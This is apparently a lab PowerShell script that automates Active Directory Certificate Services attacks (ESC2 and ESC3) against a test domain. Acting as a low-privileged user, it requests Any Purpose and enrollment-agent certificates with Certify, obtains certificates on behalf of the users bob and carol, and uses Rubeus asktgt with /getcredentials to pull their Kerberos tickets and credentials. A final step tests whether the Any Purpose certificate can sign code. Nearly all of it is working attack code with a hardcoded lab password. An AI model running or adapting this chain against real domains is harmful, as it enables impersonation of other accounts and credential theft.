<#
W3-11-srv01-windows-agent.ps1
Wave 3: ESC2 and ESC3 from Windows (Certify request-agent + Rubeus), plus Q8
(does an Any Purpose certificate sign Authenticode?).

  1. as LAB\alice: Certify request for ESC2-AnyPurpose  -> Any Purpose PFX
  2. as LAB\alice: Certify request-agent, template User, target bob, agent =
     the Any Purpose certificate                                -> bob PFX
  3. as local Administrator: Rubeus asktgt as bob, /getcredentials
  4. repeat with ESC3-Agent and target carol
  5. Q8: Set-AuthenticodeSignature with the Any Purpose certificate, then with
     the Server-Authentication-only certificate as the control

Run on SRV01 as local Administrator.
#>

param(
    [string]$Mac,
    [string]$UserName = 'LAB\alice',
    [string]$Password = 'P@ssw0rd-alice',
    [string]$Label = 'escfull'
)

$ErrorActionPreference = 'Continue'
$work = "C:\lab\w3\$Label"
New-Item -ItemType Directory -Force -Path $work | Out-Null
$transcript = "$work\attack-windows-agent-raw.txt"
function T { param([string]$s) $s | Tee-Object -FilePath $transcript -Append }

"### ESC2/ESC3 Windows transcript, label=$Label, $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss') local" | Set-Content -Path $transcript -Encoding UTF8
T "host: $env:COMPUTERNAME"

function Invoke-AsAlice {
    param([string]$ScriptBody, [string]$Name)
    $file = "$work\$Name.ps1"
    Set-Content -Path $file -Value $ScriptBody -Encoding ASCII
    $cred = New-Object System.Management.Automation.PSCredential(
        $UserName, (ConvertTo-SecureString $Password -AsPlainText -Force))
    $p = Start-Process -FilePath 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' `
        -Credential $cred -LoadUserProfile -WindowStyle Hidden -PassThru -Wait `
        -ArgumentList @('-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-File',$file)
    return $p.ExitCode
}

function Get-Base64Pfx {
    param([string]$File)
    if (-not (Test-Path $File)) { return $null }
    $raw = Get-Content $File -Raw
    return (($raw -split "`r?`n" | Where-Object { $_ -match '^[A-Za-z0-9+/=]{400,}$' } | Select-Object -First 1))
}

# ---------------------------------------------------------------- 1. agent --
T ''
T '########## 1. as LAB\alice: Any Purpose certificate (ESC2) ##########'
$body1 = @"
& C:\tools\Certify.exe request --ca CA01.lab.local\LAB-CA01-CA --template ESC2-AnyPurpose --out-file $work\anypurpose.txt
'exit=' + `$LASTEXITCODE | Add-Content $work\anypurpose.exit.txt
"@
T "`$ Certify.exe request --template ESC2-AnyPurpose   (run as $UserName)"
$null = Invoke-AsAlice -ScriptBody $body1 -Name 'alice-anypurpose'
$ap = Get-Base64Pfx -File "$work\anypurpose.txt"
if ($ap) {
    (Get-Content "$work\anypurpose.txt" -Raw -split "`r?`n" | Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{400,}$' }) | ForEach-Object { T $_ }
    T ("Any Purpose PFX base64 length = {0}" -f $ap.Length)
    Set-Content -Path "$work\anypurpose.b64" -Value $ap -Encoding ASCII
} else { T 'FAIL: no Any Purpose PFX' }

# ------------------------------------------------------------ 2. ESC2 OBO ---
T ''
T '########## 2. as LAB\alice: request-agent for bob via the v1 User template (ESC2 path) ##########'
if ($ap) {
    $body2 = @"
& C:\tools\Certify.exe request-agent --ca CA01.lab.local\LAB-CA01-CA --template User --target bob --agent-pfx $ap --out-file $work\bob-anypurpose.txt
'exit=' + `$LASTEXITCODE | Add-Content $work\bob-anypurpose.exit.txt
"@
    $null = Invoke-AsAlice -ScriptBody $body2 -Name 'alice-obo-bob'
    $bob = Get-Base64Pfx -File "$work\bob-anypurpose.txt"
    (Get-Content "$work\bob-anypurpose.txt" -Raw -split "`r?`n" | Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{400,}$' }) | ForEach-Object { T $_ }
    if ($bob) {
        T ''
        T '########## 3. Rubeus asktgt as bob with the agent-issued certificate ##########'
        T "`$ Rubeus.exe asktgt /user:bob /domain:lab.local /certificate:<base64> /getcredentials /nowrap"
        (& C:\tools\Rubeus.exe asktgt /user:bob /domain:lab.local /certificate:$bob /getcredentials /nowrap 2>&1) |
            Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{200,}$' } | ForEach-Object { T "$_" }
    } else { T 'FAIL: no bob PFX' }
}

# ------------------------------------------------------------ 4. ESC3 ------
T ''
T '########## 4. ESC3 Windows path: CRA agent -> carol via the v1 User template ##########'
$body3 = @"
& C:\tools\Certify.exe request --ca CA01.lab.local\LAB-CA01-CA --template ESC3-Agent --out-file $work\cra.txt
'exit=' + `$LASTEXITCODE | Add-Content $work\cra.exit.txt
"@
$null = Invoke-AsAlice -ScriptBody $body3 -Name 'alice-cra'
$cra = Get-Base64Pfx -File "$work\cra.txt"
if ($cra) {
    Set-Content -Path "$work\cra.b64" -Value $cra -Encoding ASCII
    $body4 = @"
& C:\tools\Certify.exe request-agent --ca CA01.lab.local\LAB-CA01-CA --template User --target carol --agent-pfx $cra --out-file $work\carol-cra.txt
'exit=' + `$LASTEXITCODE | Add-Content $work\carol-cra.exit.txt
"@
    $null = Invoke-AsAlice -ScriptBody $body4 -Name 'alice-obo-carol'
    $carol = Get-Base64Pfx -File "$work\carol-cra.txt"
    (Get-Content "$work\carol-cra.txt" -Raw -split "`r?`n" | Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{400,}$' }) | ForEach-Object { T $_ }
    if ($carol) {
        T "`$ Rubeus.exe asktgt /user:carol /domain:lab.local /certificate:<base64> /getcredentials /nowrap"
        (& C:\tools\Rubeus.exe asktgt /user:carol /domain:lab.local /certificate:$carol /getcredentials /nowrap 2>&1) |
            Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{200,}$' } | ForEach-Object { T "$_" }
    } else { T 'FAIL: no carol PFX' }
} else { T 'FAIL: no CRA PFX' }

# ------------------------------------------------------------ 5. Q8 --------
T ''
T '########## 5. Q8: Any Purpose certificate as an Authenticode signer ##########'
T '(control: the Server-Authentication-only certificate from ESC15-V1ESS)'
if (-not (Test-Path "$work\serverauth.b64")) {
    $body6 = @"
& C:\tools\Certify.exe request --ca CA01.lab.local\LAB-CA01-CA --template ESC15-V1ESS --out-file $work\serverauth.txt
'exit=' + `$LASTEXITCODE | Add-Content $work\serverauth.exit.txt
"@
    $null = Invoke-AsAlice -ScriptBody $body6 -Name 'alice-serverauth'
    $sa = Get-Base64Pfx -File "$work\serverauth.txt"
    if ($sa) { Set-Content -Path "$work\serverauth.b64" -Value $sa -Encoding ASCII }
}
function Test-Authenticode {
    param([string]$B64, [string]$LabelName)
    $bytes = [Convert]::FromBase64String($B64)
    $cert = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2($bytes, '',
        [System.Security.Cryptography.X509Certificates.X509KeyStorageFlags]::Exportable)
    T ("--- {0}: subject='{1}' hasPrivateKey={2}" -f $LabelName, $cert.Subject, $cert.HasPrivateKey)
    $target = "$work\signed-$LabelName.ps1"
    Set-Content -Path $target -Value "Write-Output 'authenticode test'" -Encoding ASCII
    try {
        $res = Set-AuthenticodeSignature -Certificate $cert -FilePath $target -ErrorAction Stop
        T ("    Set-AuthenticodeSignature status = {0}  ({1})" -f $res.Status, $res.StatusMessage)
    } catch {
        T ("    Set-AuthenticodeSignature threw: {0}" -f $_.Exception.Message)
    }
    $chk = Get-AuthenticodeSignature -FilePath $target
    T ("    Get-AuthenticodeSignature  status = {0}  signer='{1}'" -f $chk.Status, $chk.SignerCertificate.Subject)
    # certutil -verify on a signed file is not a thing; verify the chain instead
    T ("    chain build: {0}" -f (Test-Certificate -Cert $cert -ErrorAction SilentlyContinue))
    T ''
}
if ($ap) { Test-Authenticode -B64 $ap -LabelName 'anypurpose' }
$saPath = "$work\serverauth.b64"
if (Test-Path $saPath) {
    Test-Authenticode -B64 (Get-Content $saPath -Raw).Trim() -LabelName 'serverauth'
} else {
    T 'serverauth control certificate not present on this host'
}

T ''
T 'RESULT: WINDOWS_AGENT_DONE'
Get-Content $transcript | Write-Host
